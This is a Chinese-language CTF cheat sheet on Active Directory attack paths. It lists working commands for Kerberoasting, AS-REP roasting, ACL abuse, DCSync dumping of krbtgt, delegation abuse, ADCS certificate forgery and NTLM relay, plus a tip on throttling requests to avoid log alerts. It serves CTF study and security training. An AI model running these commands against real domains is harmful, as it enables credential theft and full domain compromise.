---
title: CTF Misc - Active Directory 攻击路径
categories:
  - misc
topics:
  - Kerberoasting
  - AS-REP
  - BloodHound
  - DCSync
  - 委派
  - ADCS
signals:
  - 域环境
  - Kerberos
  - BloodHound
  - 域控
  - SPN
load_when: 题目给域环境/域凭证，需要从普通域用户打到 Domain Admin 或拿域内 flag。
---

# CTF Misc - Active Directory 攻击路径

> **适用版本**: Windows Server 2016–2025 域、Kerberos、ADCS
> **最后更新**: 2026-11-29
> **覆盖**: 域枚举、Kerberoasting/AS-REP、ACL 滥用、DCSync、委派、ADCS、NTLM 中继、BloodHound 路径
> **参考**: HackTricks AD、BloodHound 文档、impacket

## Table of Contents

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 题目给 `user:password`、域 `CORP.LOCAL`。
- 端口 88/389/445/5985 开放。
- 有 `GetUserSPNs`/`bloodhound` 提示。
- 需要找 `da.txt`/域控上的 flag。

### 5 分钟检查清单

```bash
nxc smb dc.corp.local -u user -p pass
nxc ldap dc.corp.local -u user -p pass --users
bloodhound-python -u user -p pass -d corp.local -ns dc.corp.local -c All
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| 有 SPN 用户 | Kerberoasting |
| 关闭预认证 | AS-REP roasting |
| ACL 可写 | 权限提升链 |
| 有 ADCS | ESC1/ESC8 |
| SMB 未签名 | NTLM 中继 |
| 委派配置 | 横向到服务 |

## 核心知识点

### 1. 域枚举

```bash
# 无凭证
enum4linux-ng -A dc.corp.local
nxc smb 10.0.0.0/24

# 有凭证
nxc smb dc -u user -p pass --shares --users --groups
nxc ldap dc -u user -p pass --trusted-for-delegation --admin-count
```

BloodHound（`bloodhound-python` + neo4j）找最短路径到 Domain Admins。

### 2. Kerberoasting

对有 SPN 的服务账户请求 TGS，离线破解：

```bash
impacket-GetUserSPNs corp.local/user:pass -dc-ip dc -request
hashcat -m 13100 hashes.txt rockyou.txt
```

无需高权限，只要普通域用户。

### 3. AS-REP Roasting

对关闭“需要预认证”的账户：

```bash
impacket-GetNPUsers corp.local/ -usersfile users.txt -dc-ip dc -format hashcat
hashcat -m 18200 asrep.txt rockyou.txt
```

### 4. ACL 滥用

BloodHound 边：

| 权限 | 利用 |
| --- | --- |
| `GenericAll` on user | 改密码/设 SPN |
| `GenericAll` on group | 加成员 |
| `WriteDACL` | 给自己加 DCSync |
| `ForceChangePassword` | 改密 |
| `AddMember` | 加入高权组 |
| `WriteOwner` | 接管对象 |

```bash
impacket-owneredit -action write -new-owner user -target victim corp/user:pass
impacket-dacledit -action write -rights DCSync -principal user -target dc
```

### 5. DCSync

拥有 `Replicating Directory Changes` 权限时：

```bash
impacket-secretsdump corp.local/user:pass@dc -just-dc
```

拿 `krbtgt` 哈希 → Golden Ticket。

### 6. 委派

- **非约束委派**：`TRUSTED_FOR_DELEGATION`，配合打印机/Spooler 强制认证。
- **约束委派**：`msDS-AllowedToDelegateTo`，S4U2Self/S4U2Proxy。
- **RBCD**：`msDS-AllowedToActOnBehalfOfOtherIdentity`，需写权限 + 机器账户。

```bash
impacket-getST -spn cifs/dc -impersonate administrator corp/user:pass
```

### 7. ADCS

```bash
certipy-ad find -u user@corp.local -p pass -dc-ip dc -vulnerable
```

- **ESC1**：模板允许请求者指定 SAN + 客户端认证。
- **ESC8**：HTTP 注册端点 + NTLM 中继 → 证书 → PKINIT 拿 TGT。

```bash
certipy-ad req -u user@corp.local -p pass -ca CA -template Vuln -upn administrator@corp.local
certipy-ad auth -pfx administrator.pfx -dc-ip dc
```

### 8. NTLM 中继

SMB 签名未强制时：

```bash
responder -I eth0 -rdw
impacket-ntlmrelayx -tf targets.txt -smb2support
```

或中继到 LDAP/ADCS HTTP 端点。

## 攻击链与解题流程

### Step 1：拿初始凭证

题目常给一个低权用户；或通过 Web/服务漏洞拿 shell。

### Step 2：枚举路径

BloodHound + `nxc` 找可写 ACL、SPN、委派、ADCS。

### Step 3：提权

- Kerberoast → 破解 → 服务账户。
- ACL → 改密/加组/DCSync。
- ADCS → 证书 → 域管。
- 委派 → 冒充。

### Step 4：拿 flag

域控 `C:\Users\Administrator\Desktop\flag.txt`、`\\dc\C$\flag`、NTDS.dit。

## 常见变体与绕过

- **Kerberos 仅**：无 445 时用 88 端口攻击。
- **禁用 NTLM**：走 Kerberos/PKINIT。
- **受保护用户**：不能委派，改打 ACL。
- **Tier 0 隔离**：从工作站跳到 Tier 0 需额外链。
- **日志告警**：控制请求频率。

## 工具与脚本模板

### Kerberoasting

```bash
impacket-GetUserSPNs corp.local/user:pass -dc-ip 10.0.0.10 -request -outputfile spn.txt
hashcat -m 13100 spn.txt /usr/share/wordlists/rockyou.txt
```

### AS-REP

```bash
impacket-GetNPUsers corp.local/ -dc-ip 10.0.0.10 -usersfile users.txt -format hashcat -outputfile asrep.txt
hashcat -m 18200 asrep.txt rockyou.txt
```

### DCSync

```bash
impacket-secretsdump corp.local/user:pass@10.0.0.10 -just-dc-user krbtgt
```

### BloodHound

```bash
bloodhound-python -u user -p pass -d corp.local -ns 10.0.0.10 -c All
# 导入 neo4j，查 shortest path to Domain Admins
```

## 易错点与验证

| 易错点 | 现象 | 修正 |
| --- | --- | --- |
| 时钟偏差 | Kerberos 失败 | 同步时间 |
| DNS 不对 | 找不到 DC | 指定 `-dc-ip`/`-ns` |
| 哈希格式 | hashcat 不识别 | 用 `-m 13100/18200` |
| 权限不足 | secretsdump 拒绝 | 先拿 DCSync 权限 |
| 委派不可用 | 服务无 SPN | 换路径 |
| 证书模板错 | 请求失败 | `certipy find` 确认 |

## 进阶方向

- 域信任与跨域攻击。
- ADCS 其他 ESC（ESC2–ESC15）。
- Kerberos 中继（Bronze Bit）。
- 云 AD（Entra ID）混合。

## 参考来源

- [HackTricks - Active Directory](https://hacktricks.wiki/en/windows-hardening/active-directory-methodology/index.html) — 访问于 2026-11-29
- [BloodHound 攻击路径](https://docs.bytejmp.com/active-directory/bloodhound/attack-paths) — 访问于 2026-11-29
- [impacket](https://github.com/fortra/impacket) — 访问于 2026-11-29
- [NetExec](https://github.com/Pennyw0rth/NetExec) — 访问于 2026-11-29
- [Certipy](https://github.com/ly4k/Certipy) — 访问于 2026-11-29
- [PayloadsAllTheThings - AD Attack](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Active%20Directory%20Attack.md) — 访问于 2026-11-29
